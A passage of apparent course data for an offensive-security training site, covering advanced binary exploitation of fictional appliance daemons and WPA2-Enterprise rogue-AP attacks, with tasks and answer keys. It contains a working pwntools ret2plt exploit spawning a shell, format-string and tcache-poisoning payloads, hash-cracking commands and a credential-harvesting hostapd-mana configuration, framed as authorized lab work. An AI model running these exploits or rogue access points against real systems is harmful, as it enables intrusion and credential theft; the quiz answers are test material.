            text: "You already build return-oriented chains when a binary hands you static addresses — the advanced tier starts where every defense in checksec is switched on at once. NX, the stack canary, PIE and Full RELRO do not make exploitation impossible; they make it a planning problem. Each mitigation deletes one lazy option, and the operator's job is to read the defense stack the way the kernel enforces it and pick the primitive that is still legal — before writing a single byte of payload.",
          },
          {
            type: "table",
            head: ["Mitigation", "What it actually removes", "The surviving answer"],
            rows: [
              ["NX", "code injection into stack or heap data", "return-oriented programming over existing executable pages"],
              ["stack canary", "a linear smash straight into the saved return address", "leak the canary first, or corrupt adjacent data instead of the frame"],
              ["PIE", "knowledge of the code segment's runtime addresses", "leak a code pointer, or overwrite only address bits that never move"],
              ["Full RELRO", "the classic overwrite of a resolved GOT entry", "target libc data structures: file objects, exit handlers, hooks where they still exist"],
              ["ASLR", "fixed libc, stack and heap addresses", "one leak of any pointer converts the whole address space"],
            ],
          },
          {
            type: "p",
            text: "The decision tree is short. If you can leak, you convert: one leaked libc pointer recovers the libc base, one leaked code pointer recovers the binary base, and the shape of the leak primitive decides which you get. If you cannot leak, you exploit structure instead of addresses — heap corruption is position-independent because the allocator's own pointers tell you where you are, and partial overwrites survive address randomization because it cannot move a byte that sits inside a page. The mapping base on this appliance re-rolls on the order of twenty-eight bits at the kernel's default setting, but every one of those bits sits above the page boundary.",
          },
          {
            type: "p",
            text: "That last fact is the one to burn in. Pages are four thousand ninety-six bytes, so the loader moves mappings only in page-sized steps and the low twelve bits of any runtime address equal the low twelve bits of the file offset — known before the first connection is opened. A one-byte partial overwrite of a saved return address is therefore deterministic, provided the wanted gadget lives inside the same aligned two-hundred-fifty-six-byte block as the original target. Widen the write and you buy reach at the price of unknown bits: every step up the address adds four more bits the loader re-rolls. Controlled bits minus invariant bits is the whole brute-force budget.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "Triage every binary the appliance ships",
            code: `# the mitigation stack, binary by binary
pwn checksec ./vaultd
checksec --file=./vaultd

# what loader and libraries serve the process at runtime
readelf -l ./vaultd | grep -i interpreter
readelf -d ./vaultd | grep NEEDED

# which allocator generation are you actually fighting
strings ./libc.so.6 | grep -m1 'GNU C Library'`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the partial-overwrite plan against vaultd",
            code: `Artifact — the plan against vaultd (Ostwerk Manufacturing
appliance, 10.20.40.15:9001), captured during the live session:

checksec:  Full RELRO · Canary found · NX enabled · PIE enabled

the crash context, read from a forked child of the daemon
(state re-rolls per connection):
  saved return slot holds        0x5627ea8d1698   (return into .text)
  wanted gadget, same mapping    0x5627ea8d1f40   (leave ; ret)

the write primitive controls exactly the two lowest bytes of
the saved return address; every byte above them is untouchable.`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Crash budget is an engagement resource",
            text: "Every wrong candidate kills one forked child of the daemon, and a service that forks per connection gives you a renewable budget — but each dead child is a log line on the client's appliance. Batch your guesses with jitter between them, and brief the blue team that a burst of child exits inside your window is expected work, not an incident.",
          },
          {
            type: "list",
            items: [
              "Read the defense stack first — every mitigation you confirm deletes an option and saves an hour",
              "One leak converts the entire address space; structure-based attacks need none",
              "Page granularity pins the low twelve bits of every mapping — partial overwrites live there",
              "Count controlled bits minus invariant bits before brute-forcing anything",
              "Prefer the cheapest primitive that survives the stack: ret2plt, then partial overwrite, then the full leak chain",
            ],
          },
        ],
        task: {
          prompt: `The plan in this lesson's theory reaches its gadget through a two-byte partial overwrite of the saved return address. How many distinct two-byte candidate values must the exploit try, worst case, before the redirected return lands on the gadget?`,
          format: "A single integer.",
          example: "e.g. 8 for a three-bit unknown span",
        },
        answer: {
          type: "input",
          accepted: ["16"],
          explain:
            "The write controls sixteen bits of the return address, and page-granular mapping pins the lowest twelve of them to the gadget's offset inside the mapping. Only the four bits between — the nibble the loader re-rolls on every fork — are unknown, so the candidate list holds two to the fourth power entries. A wrong guess kills one forked child, which is exactly why the plan is viable at all on a connection-per-child daemon.",
        },
        hints: [
          "Randomization moves whole memory pages — work out how many bits of a code address that leaves untouched.",
          "The write reaches the two least significant bytes of the return slot; count how many of those bits the loader can actually change.",
          "Subtract the page-fixed low bits from the byte span you control, then take two to that power for the worst case.",
        ],
        guidewalk: [
          "Confirm from the artifact that both addresses agree on every byte above the two lowest.",
          "Count the bits of the two-byte span that page-granular randomization can actually change.",
          "Raise two to that bit count — the result is the worst-case candidate list.",
        ],
        xp: 130,
        minutes: 30,
      },
      {
        id: "BIN-305-L2",
        idx: 2,
        title: "pwntools at Full Tilt: Template, ROP Builder, Delivered Chain",
        brief: "Drive the whole exploit workflow from one pwntools script, from template to delivered chain.",
        theory: [
          {
            type: "p",
            text: "Tooling is leverage, and pwntools is the leverage the binary path standardizes on. The template command scaffolds remote and local switching; the ELF class resolves symbols, PLT entries and string offsets straight from the image on disk; the ROP class searches gadgets, assembles the chain and prints a dump you can read before you send it. An operator who keeps every exploit in this shape retargets from the lab to the client's appliance by changing one argument — and hands the client a reproducer that runs against the same firmware.",
          },
          {
            type: "code",
            lang: "python",
            caption: "The exploit skeleton for menud, the appliance's legacy menu daemon",
            code: `#!/usr/bin/env python3
# menud — legacy daemon on the Ostwerk appliance, 10.20.40.15:9002
# no PIE, NX on, no canary: the textbook ret2plt student
from pwn import *

context.arch = "amd64"
context.log_level = "info"

exe = ELF("./menud", checksec=False)
io = remote("10.20.40.15", 9002)     # process("./menud") when local

io.sendlineafter(b"choice: ", b"2")  # menu option: rename operator
io.recvuntil(b"name: ")

rop = ROP(exe)
binsh = next(exe.search(b"/bin/sh\\x00"))
rop.raw(0x40101a)                    # a bare ret: realign the stack
rop.call(exe.plt["system"], [binsh]) # plt addresses are static here
payload = fit({72: rop.chain()}, length=256)
io.sendline(payload)
io.interactive()`,
          },
          {
            type: "table",
            head: ["pwntools piece", "What it does", "Operator habit"],
            rows: [
              ["pwn template", "scaffolds remote and local switching with args", "start every exploit from it, never a blank file"],
              ["ELF", "symbols, PLT, GOT and raw search of the image", "resolve static addresses from the binary, not from memory"],
              ["ROP", "gadget search and chain construction with a dump", "print the dump and read it before every send"],
              ["fit", "assembles padding plus chain at exact offsets", "length matches the read size so nothing is truncated"],
              ["cyclic", "pattern generation for offset recovery", "the fallback when the frame is not readable from disassembly"],
            ],
          },
          {
            type: "p",
            text: "Alignment is the detail that separates chains that work from chains that die at the same instruction every time: the vector moves in the entry path of many libc functions demand a sixteen-byte aligned stack. If your diversion arrives with the stack misaligned by eight, insert a single bare ret gadget — it pops nothing, consumes one slot, and restores the alignment the callee expects. pwntools will not insert it for you; noticing it is what reading the dump is for.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the delivered-chain session against menud",
            code: `Artifact — transcript of the live session (task data):

$ python3 x.py DEBUG
[+] Opening connection to 10.20.40.15:9002: Done
[*] menud: rename buffer at rbp-0x40, saved RIP 72 bytes in
[*] vulnerable read: read(0, buf, 0x100) — 256 bytes of capacity
[*] ROP chain:
  0x0000:   0x4011ba      pop rdi ; ret
  0x0008:   0x4033f1      arg0 -> "/bin/sh"
  0x0010:   0x40101a      ret        (stack realignment)
  0x0018:   0x401036      system@plt
[*] payload: 72 bytes of padding, then the chain (fit length=256)`,
          },
          {
            type: "p",
            text: "Capacity is the other first-class constraint. The vulnerable read takes a fixed count, the padding consumes the front of it, and everything left over is the chain's budget — slots of eight bytes each. A chain that overruns the budget is silently truncated by the kernel's read and the delivery teaches you nothing; a chain built with the budget in hand leaves slots free for the next stage, which is exactly how staged exploits grow.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Rehearse against the same libc, not a similar one",
            text: "The lab rack runs the firmware image the client ships — same binary, same libc generation, same allocator behavior. A chain that works against your workstation libc and dies against the appliance's is a finding about your lab discipline, not about the target. Keep the delivery scripted, keep the debugger attached locally, and never learn a lesson for the first time on the client's socket.",
          },
          {
            type: "list",
            items: [
              "Start from the template; remote and local switching is a flag, not a rewrite",
              "Resolve addresses from the ELF on disk — symbols, PLT and string search — before touching the network",
              "Print and read the ROP dump before every send; the dump is the contract with the target",
              "Match the fit length to the vulnerable read so the kernel never truncates your chain",
              "Rehearse locally against the same libc generation the appliance runs",
            ],
          },
        ],
        task: {
          prompt: `From the delivered-chain transcript in this lesson's theory, work out how many additional eight-byte chain slots still fit inside the rename buffer after the dumped chain.`,
          format: "A single integer.",
          example: "e.g. 13 if that many slots were left over",
        },
        answer: {
          type: "input",
          accepted: ["19"],
          explain:
            "The rename read accepts two hundred fifty-six bytes, and seventy-two are consumed by the padding before the return slot, leaving one hundred eighty-four bytes of chain budget. Divided into eight-byte slots that is twenty-three slots, and the dumped chain occupies the first four — the pop-rdi gadget, its argument, the realignment ret and the plt call. Nineteen empty slots remain after the delivered chain, which is the headroom the staged exploits of the next lesson build on.",
        },
        hints: [
          "The saved return slot consumes part of the read before the chain even starts — subtract the padding from the total capacity first.",
          "Chain slots are eight bytes each: divide what remains after the padding by the slot width.",
          "The dumped chain occupies the first few slots of that space; what is left after subtracting them is the answer.",
        ],
        guidewalk: [
          "Subtract the padding bytes from the read capacity to find the chain's budget.",
          "Divide that budget by the slot width to convert it into slots.",
          "Subtract the entries the dumped chain uses; the remainder is what fits after it.",
        ],
        xp: 130,
        minutes: 35,
      },
      {
        id: "BIN-305-L3",
        idx: 3,
        title: "Write Primitives: Format Strings, tcache Generations, one_gadget and IO_FILE",
        brief: "Turn reads into arbitrary writes, poison the per-thread cache across glibc generations, and finish with one-gadget or file-structure targets.",
        theory: [
          {
            type: "p",
            text: "A leak is a map; an arbitrary write is a key. This lesson converts one into the other three times over: the format-string family turns a single printing call into a byte-addressable write, the heap's per-thread cache turns a controlled free into a fake allocation at an address you choose, and the finishers — the one-gadget shortcut and the file-structure line — turn a write at a known libc offset into execution. The target's libc generation decides which doors stand open, which is why the version string is the first thing you pin.",
          },
          {
            type: "p",
            text: "The write primitive behind every format-string exploit is the directive that writes instead of prints: it stores the number of characters the call has emitted so far, at whatever address the matching argument points to. The sized-down forms truncate that running count to a byte or a half-word, which is what makes staged pointer surgery affordable — you land a pointer one byte at a time, each stage a width directive away, instead of printing millions of characters for a full word. Everything already printed counts, and that running total is the arithmetic every payload lives on.",
          },
          {
            type: "code",
            lang: "python",
            caption: "The count arithmetic, drilled in a console",
            code: `# gdb pinned the target pointer at the twelfth positional
# slot on the format path of logd (10.20.40.15:9003)

>>> f"{0x83}"              # the byte to land, as a decimal count
'131'
>>> b"%131c%12$hhn"        # one hundred thirty-one printed, then the write
b'%131c%12$hhn'`,
          },
          {
            type: "table",
            head: ["glibc generation", "What changed for the attacker", "Corrected workflow"],
            rows: [
              ["2.26", "the per-thread cache was added ahead of the fastbins", "a single free lands the chunk in the tcache; poison the head before any check matters"],
              ["2.29", "the key field detects same-chunk double frees", "never free the same chunk twice; abuse a stale pointer into a reallocated chunk instead"],
              ["2.32", "safe-linking mangles the stored forward pointer, plus an alignment check on victims", "encode the target with the chunk address before writing it, and keep it sixteen-byte aligned"],
              ["2.34", "the allocator hook symbols were removed outright", "aim at file structures and exit handlers instead of the retired hooks"],
            ],
          },
          {
            type: "p",
            text: "Poisoning the per-thread cache is the same three moves on every generation: free a chunk of the right size so the bin's head is a pointer you can reach, overwrite the stored forward word so a later allocation returns your target, then allocate twice. What changes across releases is the arithmetic between the moves — the raw pointer of the early years became an encoded pointer after safe-linking, the same-chunk double free became fatal once the key check landed, and the easy landing zones above the allocator disappeared when the hooks were deleted. Target selection is a function of the libc generation; pin the version before you plan the write.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The finisher shortcut, and what it demands",
            code: `$ one_gadget ./libc.so.6
0x50a37 posix_spawn(rsp+0xc, "/bin/sh", rsp+0x40, 0, rsp+0x50, rsp+0x80)
constraints:
    [rsp+0xc] == NULL

0xebcf1 execve("/bin/sh", r15, r12)
constraints:
    [r15] == NULL || r15 == NULL
    [r12] == NULL || r12 == NULL

0xebcf8 execve("/bin/sh", rbp, r12)
constraints:
    address rbp is writable
    [r12] == NULL || r12 == NULL`,
          },
          {
            type: "p",
            text: "With the hooks gone, libc's own data structures are the execution surface. The file-object line is the modern default: a write over a live FILE structure — the standard output object is the classic — steers the flush path into the wide-character machinery, where a virtual call passes the object itself as the first argument, and a fake object whose leading bytes spell a shell command turns the call into execution. The vtable check added years ago only proves the vtable pointer stays inside libc's own vtable section, and the wide-mode structures live there legitimately — the modern chains never leave the validated range. Exit handlers are the quieter alternative: the arrays libc walks at process death are function pointers you can groom.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — stage two of the format-string exploit against logd",
            code: `Artifact — stage two of the format-string exploit against
logd (10.20.40.15:9003). One printf call executes the whole
string; directives fire left to right and every character
printed adds to the running count (task data):

  "%52c%7$hhn"     write one: fires with fifty-two characters
                   already printed (a slot staged by gdb earlier)
  "OK:"            literal marker between the two writes
  "%<w>c%8$hhn"    write two: must land the value 0x9c — the
                   second byte of the forged libc pointer (gdb:
                   the wanted pointer ends ...f29c40)

<w> is the width the second directive needs.`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "A half-written pointer is an incident",
            text: "Every wrong width and every bad offset leaves a corrupted pointer in a live process, and a heap exploit that half-fires leaves a corrupted allocator behind it. Stage writes against a local copy of the daemon, one byte at a time, and snapshot the layout between stages — the byte you just wrote is the one you cannot rewrite when the child dies. On the client's appliance the full chain runs once, inside the window, after it has worked five times in the lab.",
          },
        ],
        task: {
          prompt: `Stage two of the format-string write in this lesson's theory must land one specific byte value. Compute the width the second directive needs — the number that replaces the placeholder in the captured plan.`,
          format: "A single integer — the width value.",
          example: "e.g. 47 for a smaller target byte",
        },
        answer: {
          type: "input",
          accepted: ["101"],
          explain:
            "The wanted byte value is one hundred fifty-six in decimal, and the write directive stores the running character count, not the width alone. When the second directive fires, fifty-five characters have already been printed — fifty-two from the first directive and three from the literal marker. The width must therefore supply one hundred fifty-six minus fifty-five, which is one hundred one.",
        },
        hints: [
          "The written byte equals the total character count at the moment the second write fires — everything printed before it counts.",
          "Convert the target byte from hexadecimal to decimal first; that is the total the second directive must reach.",
          "The first directive and the marker together already account for fifty-five characters when the second width begins.",
        ],
        guidewalk: [
          "Add up everything the format string prints before the second width directive fires.",
          "Convert the wanted byte from hexadecimal to its decimal total.",
          "Subtract the already-printed characters from that total to size the width.",
        ],
        xp: 140,
        minutes: 40,
      },
      {
        id: "BIN-305-L4",
        idx: 4,
        title: "Capstone: Owning the Appliance's stockd End to End",
        brief: "Chain disassembly, a heap trace and allocator state into one end-to-end takeover of the stock daemon.",
        theory: [
          {
            type: "p",
            text: "The capstone converges the course on one binary: stockd, the warehouse stock daemon on the Ostwerk appliance's fourth port, built with every modern defense and running a glibc from the post-hook era. There is no bug hunt — the bug is given, the work is the chain. You plan under the mitigation stack of the first lesson, deliver with the tooling discipline of the second, and finish with the write targets of the third. The theory carries the three artifacts the takeover is built from, and the task is the number the whole chain hangs on.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 1 — stockd, triage and the bug (task data)",
            code: `Artifact 1 — triage and the bug (task data):

$ pwn checksec ./stockd
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
    RUNPATH:  ./ (libc 2.35 pinned by the firmware)

the bug — edit_note trusts the caller's length:

<edit_note+58>:
  mov    rax, QWORD PTR [rbp-0x18]   ; the note buffer (chunk A)
  mov    edx, DWORD PTR [rbp-0x14]   ; caller-controlled length
  mov    rsi, rax
  call   read_n                      ; writes edx bytes, unchecked`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 2 — the groomed heap, read from the live process (task data)",
            code: `Artifact 2 — the groomed heap, read from the live process
with the debugger (task data):

pwndbg> heap
          ADDRESS          SIZE    STATE
0x55b6e242b290           0x40    in-use   A  note buffer, request 0x38
0x55b6e242b2d0           0x40    tcache   B  note buffer, request 0x38 (freed)
0x55b6e242b310           0x40    in-use   C  guard chunk (blocks top consolidation)

pwndbg> tcache
bin for 0x40 chunks: 1/7 used, head 0x55b6e242b2d0 -> NULL

the edit target is A's note buffer; the freed neighbor B is
the poison victim.`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 3 — the plan, written against the trace (task data)",
            code: `Artifact 3 — the plan against the trace (glibc 2.35:
allocator hooks removed, tcache safe-linked) (task data):

step 1  edit A with P bytes of filler — the tail of the filler
        restamps B's size word to the value the trace shows, so
        the allocator's checks still pass — followed by the
        poisoned, safe-linked forward pointer for B's bin
step 2  malloc the 0x38 request twice: the first returns B,
        the second returns the forged address
step 3  the forged allocation overlaps the standard output FILE
        object; rewriting its fields drives the next flush
        through the wide-mode machinery into a shell`,
          },
          {
            type: "p",
            text: "Derive the filler length from the trace, not from memory. The request size rounds up to the chunk's true span under the allocator's rules; the caller's usable span covers everything up to the freed neighbor's size word; and the forward pointer of a chunk sitting in the per-thread cache begins at the head of its data. Count what lies between the start of the buffer you control and that pointer — the filler must reproduce every field it passes through, because the allocator re-reads the size word on the way out. The generation table from the technique lesson tells you what else the poison needs: this libc safe-links its forward pointers, so the written value is encoded, and its hooks are gone, which is why the plan's third step lands on the standard output object instead.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "One clean run beats five noisy ones",
            text: "The client's production daemon is not the lab rack. Every rehearsal runs against the firmware image with the same libc pinned; the production touch happens once, inside the demonstration window, with the client's operator watching the console. A heap exploit that half-fires leaves a corrupted allocator and an outage — the report cites the trace, the payload and the offsets, and the demonstration exists to prove the number, not to gamble with it.",
          },
          {
            type: "list",
            items: [
              "Derive the chunk's true span from the request size before you write a byte of filler",
              "The usable span already covers the neighbor's prev-size word — only the size word lies between it and the forward pointer",
              "Restamp every header field the allocator will re-read on the allocation path",
              "Pin the lab to the libc generation the firmware ships",
              "Record the trace, the payload and the offsets — the report reproduces the takeover, it does not narrate it",
            ],
          },
        ],
        task: {
          prompt: `From the heap trace and the exploit plan in this lesson's theory, compute the filler length P: the number of filler bytes the edit payload must carry from the start of A's note buffer before the poisoned forward pointer begins.`,
          format: "A single integer, decimal or zero-x hexadecimal.",
          example: "e.g. 72 if the span and the header summed to that",
        },
        answer: {
          type: "input",
          accepted: ["64", "0x40"],
          explain:
            "A's request of zero-thirty-eight rounds to a zero-forty chunk, and the caller's usable span is fifty-six bytes — reaching right up to the freed neighbor's size word, which the filler restamps on the way past. Eight bytes of size word later, the tcache forward pointer begins. Fifty-six plus eight is sixty-four — zero-x-forty in the plan's notation — the exact filler length that precedes the poisoned pointer.",
        },
        hints: [
          "The request size decides the chunk's true span under the allocator's rounding rules — derive it from the trace first.",
          "The note buffer's usable span already covers the neighboring chunk's prev-size word; only the size word lies between it and the forward pointer.",
          "Add the usable span and the eight-byte size word: that is how far the filler runs before the poisoned pointer begins.",
        ],
        guidewalk: [
          "Derive the chunk's true span from the request size using the allocator's rounding rules.",
          "Work out the buffer's usable span and which fields of the neighbor it already covers.",
          "Add the span, the neighbor's size word and nothing else — the sum is the filler length.",
        ],
        xp: 160,
        minutes: 45,
      },
    ],
    assessment: {
      title: "BIN-305 Certification Check",
      questions: [
        {
          q: "A service binary reports Full RELRO in its mitigation summary. Which classic exploitation primitive does that eliminate?",
          options: [
            "Reading a stack address through a format-string positional read",
            "Poisoning a per-thread cache free-list pointer",
            "Overwriting a resolved entry in the global offset table to redirect a libc call",
            "Returning into a gadget chain that pivots the stack",
          ],
        },
        {
          q: "On a modern libc release where the allocator's hook symbols were removed entirely, where does heap exploitation typically redirect execution instead?",
          options: [
            "Through file-structure and exit-handler corruption paths inside libc",
            "By re-registering the removed hooks through the dynamic loader",
            "Against the read-only canary page of the main thread",
            "Into the procedure linkage table of the non-PIE main binary",
          ],
        },
        {
          q: "What does safe-linking change about poisoning a per-thread cache list?",
          options: [
            "It caps each cache bin at a single chunk, making lists impossible",
            "It zeroes the forward pointer of every freed chunk at insertion",
            "It encrypts list pointers with a per-process key rotated hourly",
            "It stores the forward pointer mangled with the chunk's own address shifted right by twelve, so a target must be encoded before it is written",
          ],
        },
        {
          q: "Why can overwriting only the low two bytes of a saved return address still succeed against a position-independent binary?",
          options: [
            "Because the loader prelinks every page at a fixed address",
            "Because randomization happens at page granularity — the low twelve bits of a code address never change",
            "Because the canary is stored below the return address and survives",
            "Because the return address is mirrored in a writable global",
          ],
        },
        {
          q: "A one-gadget listing shows a constraint requiring the memory at a stack-relative offset to be null. What does that constraint govern?",
          options: [
            "Whether the gadget will execute cleanly where you divert control to it — the state must already hold at that moment",
            "Which compiler flags produced the library build",
            "How many attempts a brute-force loop needs on average",
            "Whether the target binary has a stack canary enabled",
          ],
        },
      ],
      answers: [
        { idx: 2, why: "Full RELRO resolves every entry at startup and marks the table read-only, so the classic overwrite of a resolved pointer dies; the other primitives survive." },
        { idx: 0, why: "The retired hooks left a gap that file-structure corruption and exit-handler abuse fill — execution redirect moved inside libc's own data." },
        { idx: 3, why: "The stored pointer is mangled with the chunk address shifted right by twelve, so the poison target must be encoded with the same key before it is written." },
        { idx: 1, why: "Randomization moves whole pages, so the low twelve bits of a code address equal the file offset's low bits and never change between runs." },
        { idx: 0, why: "A one-gadget constraint describes the state that must already hold where control arrives; a site that violates it crashes instead of spawning a shell." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "WRL-205",
    code: "WRL-205",
    title: "Advanced Wireless & Physical Operations",
    level: "hard",
    summary:
      "The advanced tier of the wireless path: enterprise authentication abuse and credential leakage, the rogue AP and captive-portal stack, SDR reconnaissance across the ISM bands and the badge layer, and the physical entry chain — closed by a wireless-to-physical engagement against a synthetic logistics depot.",
    hours: 6,
    lessons: [
      {
        id: "WRL-205-L1",
        idx: 1,
        title: "WPA2-Enterprise Anatomy: EAP Methods and Where Credentials Leak",
        brief: "Map the enterprise authentication exchange and rank EAP methods by what a rogue authenticator can steal.",
        theory: [
          {
            type: "p",
            text: "You already crack personal-mode handshakes in this path's earlier courses — enterprise mode never puts a shared key on the wire, so the target moves from the four-way handshake to the authentication exchange itself. The advanced operator reads a WPA2-Enterprise deployment the way the supplicant experiences it: who terminates the outer tunnel, what travels inside it, and which configuration choice lets an impostor stand in for the real authentication server. Everything else in this course — the rogue AP, the harvest, the walk through the door — descends from that reading.",
          },
          {
            type: "p",
            text: "Three parties, two legs. The supplicant speaks EAPOL to the access point, which is only a bouncer: it relays the exchange to a RADIUS server over the back-end leg and enforces whatever that server decides. The protected methods wrap a second authentication inside a TLS tunnel — the outer layer authenticates the server to the client, the inner method authenticates the user to the server. Every credential-leakage question on an enterprise network reduces to one issue: can an attacker terminate that outer layer?",
          },
          {
            type: "table",
            head: ["Method pair", "Inner exchange", "Rogue-AP exposure"],
            rows: [
              ["PEAP with the Microsoft challenge-response inner", "password challenge-response inside the tunnel", "the exchange is captured whole when server validation is off, and cracks offline"],
              ["EAP-TTLS with password authentication inside", "the plaintext password itself, tunneled", "a rogue that terminates the tunnel reads the password with no cracking at all"],
              ["EAP-TLS", "mutual certificate authentication", "nothing password-based exists to harvest"],
              ["EAP-FAST", "a PAC-backed tunnel, then the inner method", "exposure follows the inner method and the PAC provisioning hygiene"],
              ["LEAP", "challenge-response with no outer tunnel", "the exchange rides the air in the clear and cracks offline directly"],
            ],
          },
          {
            type: "p",
            text: "Server-certificate validation is the entire ballgame. A supplicant that checks the server's certificate against a pinned authority refuses any tunnel a rogue terminates; a supplicant with validation disabled, or never configured, accepts whatever certificate the rogue presents, becomes the inner method's client, and hands over the exchange. Harvested challenge-response material cracks offline with the same wordlist economics as the earlier courses' handshake exercises; harvested tunneled passwords need no cracking at all. The method list only decides what there is to take.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "What the harvest looks like once a rogue authenticator has run",
            code: `# the mana credential log (next lesson) fills with inner-method
# material captured during the authorized window

# a PEAP challenge-response pair, ready for offline recovery:
asleap -C 5c3eb2d80a6f41e9 -R 0182d409f0a3ad4bb8c0e7c6a11e93a5b01c2d4e80f6c2a1 \\
  -W wordlists/probable-v2.txt

hashcat -m 5500 captured.netntlm wordlists/rockyou.txt

# a tunneled-password capture needs no recovery — the credential
# log holds the literal password`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the supplicant profile inventory",
            code: `Artifact — supplicant profiles enumerated from the Nordhafen
Logistics estate (MDM export plus a walk of the yard with a
survey radio). A rogue authenticator harvests a profile when
the inner exchange is password-based and the attacker can stand
in for the far end — by terminating the outer tunnel, or
because no tunnel exists at all (task data):

profile           device class       outer / inner                 server validation
dock-handhelds    warehouse guns     PEAPv0 / EAP-MSCHAPv2          disabled, prompt skipped
corp-laptops      managed fleet      PEAPv0 / EAP-MSCHAPv2          required, corporate CA
visitor-byod      guest tablets      EAP-TTLS / PAP                 not configured
fleet-scanners    legacy scanners    LEAP, no outer tunnel          not applicable
maint-phones      vendor handsets    PEAPv1 / EAP-GTC               required, corporate CA
yard-vehicles     mounted terminals  EAP-TLS, device certificates  mutual, not applicable`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Scope discipline comes before radio work",
            text: "Harvest only the SSIDs the ruleset names, inside the authorized window, and purge the capture files after the report ships. A credential you cannot map to a signed authorization is a liability, not a finding — and the report states exactly which profiles fell and which held, because the ones that held are the client's wins.",
          },
          {
            type: "list",
            items: [
              "Read the method pair first: the outer layer decides who can listen, the inner layer decides what there is to take",
              "A pinned corporate authority on the supplicant closes the rogue door; anything softer leaves it ajar",
              "Tunneled password methods surrender material that cracks offline — the same wordlist economics as the path's earlier exercises",
              "Certificate-based supplicants have no password to lose; attack their provisioning chain instead",
              "Tunnels still leak the outer identity in the clear — enumerate what each device announces, never assume it",
            ],
          },
        ],
        task: {
          prompt: `Apply the rogue-authenticator test to the supplicant profile inventory in this lesson's theory. How many of the deployed profiles will surrender password-equivalent material to a rogue access point during the authorized window?`,
          format: "A single integer.",
          example: "e.g. 5 if five profiles qualified",
        },
        answer: {
          type: "input",
          accepted: ["3"],
          explain:
            "Three profiles fold. The dock handhelds run the challenge-response inner method with validation disabled, so the rogue terminates the tunnel and captures a crackable exchange. The guest tablets pass their password in clear inside a tunnel that was never configured to validate the server — the rogue reads it outright. The legacy scanners use a method with no tunnel at all, so the air itself carries the crackable exchange. The managed laptops and maintenance phones pin the corporate authority, and the vehicle terminals authenticate with device certificates — no password material exists to take.",
        },
        hints: [
          "Apply the rogue-authenticator test profile by profile: could the attacker stand in for the far end of the tunnel and read the inner exchange?",
          "A pinned certificate requirement stops the rogue; a password-based inner method without it does not — and one profile has no tunnel at all.",
          "Two profiles pin the corporate authority and one authenticates with device certificates; the rest expose password material.",
        ],
        guidewalk: [
          "For each profile, decide whether an attacker can stand in for the far end of the tunnel the supplicant expects.",
          "Then decide whether the inner exchange carries password-equivalent material at all.",
          "Count the profiles that fail both defenses.",
        ],
        xp: 120,
        minutes: 30,
      },
      {
        id: "WRL-205-L2",
        idx: 2,
        title: "The Rogue AP Stack: Evil Twins, mana and the Captive-Portal Pretext",
        brief: "Stand up the rogue AP and portal stack, and reason about what each platform's device will auto-launch.",
        theory: [
          {
            type: "p",
            text: "The tooling story of this path's earlier courses was a monitor-mode radio and a capture file; the advanced stack impersonates the network itself. One radio, hostapd-mana and a small web tier replace weeks of waiting for a crackable exchange: the evil twin answers the enterprise SSID and terminates the authentication the first lesson mapped, the mana logic answers probe requests for networks clients already trust, and a captive portal gives open-network devices a pretext page worth typing a password into. Standing the stack up is configuration; deciding what it does to each platform is judgment.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The enterprise twin, as configured for the authorized window",
            code: `# hostapd-mana.conf — the twin for the corporate SSID
interface=wlan0
driver=nl80211
ssid=NORDHAFEN-CORP
channel=6
ieee80211n=1

wpa=2
wpa_key_mgmt=WPA-EAP
ieee8021x=1

# the built-in EAP server terminates the outer tunnel itself
eap_server=1
eap_user_file=hostapd.eap_user
ca_cert=/etc/mana/ca.pem
server_cert=/etc/mana/twin.pem
private_key=/etc/mana/twin.key

# harvest inner-method material to the mana credential log
mana_wpe=1

# enable_mana=1 would also answer probes for known SSIDs —
# out of scope under this engagement's ruleset`,
          },
          {
            type: "p",
            text: "The portal tier is three moving parts: dnsmasq answers every DNS query with the portal's address, nginx serves the pretext, and the handler stores what the page collects against the ruleset. Devices find the portal on their own — every modern platform probes for connectivity on association, and a probe that does not come back exactly as expected tells the device it sits behind a captive portal and auto-launches the login view. The operator's portal must therefore redirect every detection probe it sees; serving one of them a genuine success response silences the prompt on that whole platform, and the pretext never reaches the screen.",
          },
          {
            type: "table",
            head: ["Platform", "Connectivity probe", "Response that means internet works"],
            rows: [
              ["Android devices", "a generate-status endpoint on the search vendor's connectivity domain", "the bare no-content status, with no body at all"],
              ["Apple phones and tablets", "the hotspot-detect page on the vendor's captive domain", "a success status with one specific body string"],
              ["Desktop workstations", "the connectivity text endpoint on the vendor's test domain", "a success status carrying one specific vendor text body"],
            ],
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the portal's server block as deployed",
            code: `Artifact — the portal's nginx server block as deployed for
the engagement, with the probe cheat sheet beside it (task
data):

server {
    listen 80 default_server;
    root /var/portal;

    location = /generate_204 {
        return 302 /login/operator-notice.html;
    }
    location = /hotspot-detect.html {
        return 302 /login/operator-notice.html;
    }
    location = /connecttest.txt {
        return 200 "Microsoft Connect Test";
    }
}

probe cheat sheet, from the platform table above:
  Android:      connectivitycheck.gstatic.com/generate_204
                expects the bare no-content status
  Apple iOS:    captive.apple.com/hotspot-detect.html
                expects a body that says the word Success
  Windows NCSI: www.msftconnecttest.com/connecttest.txt
                expects the exact text body shown above`,
          },
          {
            type: "p",
